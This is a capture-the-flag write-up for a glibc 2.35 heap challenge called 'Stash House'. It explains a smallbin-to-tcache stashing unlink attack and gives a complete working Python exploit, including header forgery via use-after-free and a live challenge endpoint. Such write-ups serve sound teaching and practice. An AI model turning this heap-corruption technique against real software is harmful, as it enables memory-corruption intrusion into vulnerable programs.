# Stash House — Write-up

- **Event:** Black Hat India CTF
- **Category:** Pwnable
- **Difficulty:** Hard (650 pts)
- **Target:** Stash House (`glibc 2.35`) via SSL endpoint `l-1ec008eeee674e41-16344.cb917a97.tb7.in:443` / `212.2.248.41:32581`
- **Flag:** `BlackHatIndia{sm4llb1n_t0_tc4ch3_st4sh_wr1t3s_th3_v4ult_996648de}`

---

## Challenge Overview

The challenge presents a heap management binary named `Stash House`:
- Chunks are allocated strictly via `calloc(size)` where sizes are restricted between `0x80` and `0x400`.
- Because `calloc` does not retrieve chunks directly from the tcache, traditional tcache-poisoning primitives are bypassed.
- The binary prints the address of a memory-mapped `vault` page:
  ```text
  == Stash House ==
  vault @ 0x7fc13a557000
  clearance must reach 0x700000000000.
  1) new  2) delete  3) edit  4) show  5) vault  6) exit
  >
  ```
- The `clearance` variable resides at the beginning of the vault mapping (`vault @ <addr>`), initialized to a small value (1).
- The vault opens and displays `/flag.txt` only when `clearance >= 0x700000000000`.

---

## Vulnerability & Exploitation Strategy

### 1. Smallbin Stashing Unlink Attack in Glibc 2.35
Although `calloc` bypasses direct retrieval from tcache lists, glibc's `_int_malloc` stashes remaining smallbin chunks into the corresponding tcache list when:
1. An allocation request is made for smallbin size $S$.
2. The smallbin for $S$ contains chunks.
3. The tcache list for size $S$ is **not full** (count < 7).

During stashing, glibc loops through the smallbin using:
```c
while (tcache->counts[tc_idx] < mp_.tcache_count && (tc_victim = last(bin)) != bin) {
    bck = tc_victim->bk;
    if (__glibc_unlikely (bck->fd != tc_victim))
        malloc_printerr ("malloc(): smallbin double linked list corrupted");
    bin->bk = bck;
    bck->fd = bin;
    ...
}
```
Notice the write: `bck->fd = bin`.
The `bin` pointer points into `main_arena` inside glibc, whose address is in the high virtual address range (`0x7f... > 0x700000000000`).
If `bck` points to `vault_addr - 0x10`, glibc writes `bin` (a `0x7f...` libc address) directly into `(vault_addr - 0x10)->fd`, which corresponds exactly to `vault_addr` (`clearance`)!

### 2. Bypassing Smallbin Integrity Check (`bck->fd != tc_victim`)
In glibc 2.35, unlinking `tc_victim` verifies `bck->fd == tc_victim`.
- If there is only one chunk in the smallbin, `bck` is `vault - 0x10`, where `fd` is 0 (or 1), causing a crash.
- Therefore, we require **two chunks** in the smallbin:
  - `Chunk 1` (victim returned by `calloc`)
  - `Chunk 2` (victim processed for stashing)
- Setup:
  - `Chunk 1->bk` points to `Chunk 2`.
  - `Chunk 2->fd` points to `Chunk 1` (satisfying `bck->fd == tc_victim` when unlinking `Chunk 1`).
  - `Chunk 2->bk` is overwritten to point to `vault_addr - 0x10`.
- When `calloc(0x1f0)` is requested:
  1. `Chunk 1` is unlinked and returned.
  2. Next iteration stashes `Chunk 2`. Glibc sets `bck = Chunk 2->bk = vault_addr - 0x10`.
  3. Glibc executes `bck->fd = bin`, successfully overwriting `clearance` with the `main_arena` pointer!

### 3. Heap Alignment and UAF Primitive
1. **Heap Leak**: Allocating and deleting a chunk into tcache leaks the safe-linking key (`key = chunk_addr >> 12`), giving the exact heap base (`heap_base = key << 12`).
2. **Smallbin Remaindering**:
   - Filling tcache for sizes `0x1f0` (6 chunks) and `0x400` (7 chunks).
   - Deleting large chunks and splitting them with smaller allocations creates remainders that get sorted into the `0x200` smallbin:
     - `Chunk 1` placed at `heap_base + 0x2d10` (size `0x200`).
     - `Chunk 2` placed at `heap_base + 0x3840` (size `0x200`).
3. **Chunk 2 Forgery via UAF**:
   - Slot 9 remains allocated across the boundary (`heap_base + 0x3640`).
   - Distance from Slot 9 user buffer to `Chunk 2` header is exactly `0x200` bytes.
   - Using `edit(9)`:
     ```python
     payload = b'A' * 0x200
     payload += struct.pack('<Q', 0)               # prev_size
     payload += struct.pack('<Q', 0x201)           # size (0x200 | PREV_INUSE)
     payload += struct.pack('<Q', chunk1_addr)     # fd -> Chunk 1
     payload += struct.pack('<Q', vault_addr - 0x10) # bk -> target
     ```
4. Calling `new(4, 0x1f0)` triggers stashing, writing `0x7fc13a507ed0` to `clearance`.
5. Option 5 (`vault`) checks `clearance >= 0x700000000000` and displays the flag.

---

## Exploit Script

```python
import ssl, socket, struct, time

HOST = 'l-1ec008eeee674e41-16344.cb917a97.tb7.in'
PORT = 443

def solve():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = ctx.wrap_socket(socket.create_connection((HOST, PORT), timeout=10), server_hostname=HOST)

    def recv_until(p):
        buf = b''
        while p not in buf:
            c = s.recv(1)
            if not c: break
            buf += c
        return buf.decode(errors='replace')

    banner = recv_until(b'> ')
    vault_line = [l for l in banner.split('\n') if 'vault' in l]
    vault_addr = int(vault_line[0].split('@')[1].strip(), 16)
    print(f"[*] Vault address: {hex(vault_addr)}")

    def new(slot, size):
        s.sendall(f'1\n{slot}\n{size}\n'.encode())
        recv_until(b'> ')

    def delete(slot):
        s.sendall(f'2\n{slot}\n'.encode())
        recv_until(b'> ')

    def edit(slot, data):
        s.sendall(f'3\n{slot}\n'.encode())
        time.sleep(0.05)
        s.sendall(data)
        recv_until(b'> ')

    def show(slot):
        s.sendall(f'4\n{slot}\n'.encode())
        recv_until(b'slot: ')
        res = s.recv(16)
        recv_until(b'> ')
        return res

    def open_vault():
        s.sendall(b'5\n')
        time.sleep(0.5)
        s.settimeout(2.0)
        out = b''
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk: break
                out += chunk
        except Exception:
            pass
        return out.decode(errors='replace')

    # Step 1: Leak heap base
    new(0, 0x1f0)
    delete(0)
    leak = show(0)
    key = struct.unpack('<Q', leak[:8])[0]
    heap_base = key << 12
    print(f"[*] Heap base: {hex(heap_base)}")

    # Put 6 chunks into tcache 0x1f0 (size 0x200) so 1 slot remains
    for i in range(1, 6):
        new(i, 0x1f0)
    for i in range(1, 6):
        delete(i)

    # Fill tcache 0x400 (7 chunks)
    for i in range(7):
        new(i, 0x400)
    for i in range(7):
        delete(i)

    # Prepare Chunk 1 in smallbin 0x200
    new(7, 0x400)
    new(8, 0x400) # guard
    delete(7)
    new(0, 0x200)
    new(1, 0x300) # remainder sorted into smallbin

    # Prepare Chunk 2 in smallbin 0x200
    new(9, 0x400)
    new(10, 0x400) # guard
    delete(9)
    new(2, 0x200)
    new(3, 0x300) # remainder sorted into smallbin

    chunk1_addr = heap_base + 0x2d10
    chunk2_addr = heap_base + 0x3840
    target_addr = vault_addr - 0x10

    # Overwrite Chunk 2 header via slot 9 UAF/overflow
    payload = b'A' * 0x200
    payload += struct.pack('<Q', 0)           # prev_size
    payload += struct.pack('<Q', 0x201)       # size
    payload += struct.pack('<Q', chunk1_addr) # fd -> Chunk 1
    payload += struct.pack('<Q', target_addr) # bk -> vault_addr - 0x10

    edit(9, payload)

    # Trigger stashing via calloc(0x1f0)
    new(4, 0x1f0)

    # Read flag from vault
    res = open_vault()
    print("[+] Result:\n", res)

if __name__ == '__main__':
    solve()
```

---

## Result

```text
[*] Vault address: 0x7fc13a557000
[*] Heap base: 0x555e0a072000
[+] Result:
 clearance: 0x7fc13a507ed0
BlackHatIndia{sm4llb1n_t0_tc4ch3_st4sh_wr1t3s_th3_v4ult_996648de}
```
